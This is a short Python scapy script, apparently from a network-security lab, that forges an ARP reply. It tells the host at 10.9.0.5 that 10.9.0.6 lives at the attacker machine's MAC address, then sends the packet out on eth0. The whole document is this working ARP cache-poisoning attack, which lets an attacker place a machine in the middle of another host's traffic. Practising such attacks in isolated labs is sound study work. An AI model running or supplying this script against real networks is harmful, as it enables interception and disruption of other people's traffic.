#!/usr/bin/env python3
from scapy.all import *

# MAC address and network interface of machine M
mac_addr = "02:42:0a:09:00:69"
iface = "eth0"

# Constructing the ARP reply packet
E = Ether(dst="08:00:27:c2:20:c7")  # Replace with A's MAC address
A = ARP(op=2, psrc="10.9.0.6", pdst="10.9.0.5", hwsrc=mac_addr, hwdst="08:00:27:c2:20:c7")
pkt = E/A

# Sending the packet
sendp(pkt, iface=iface)
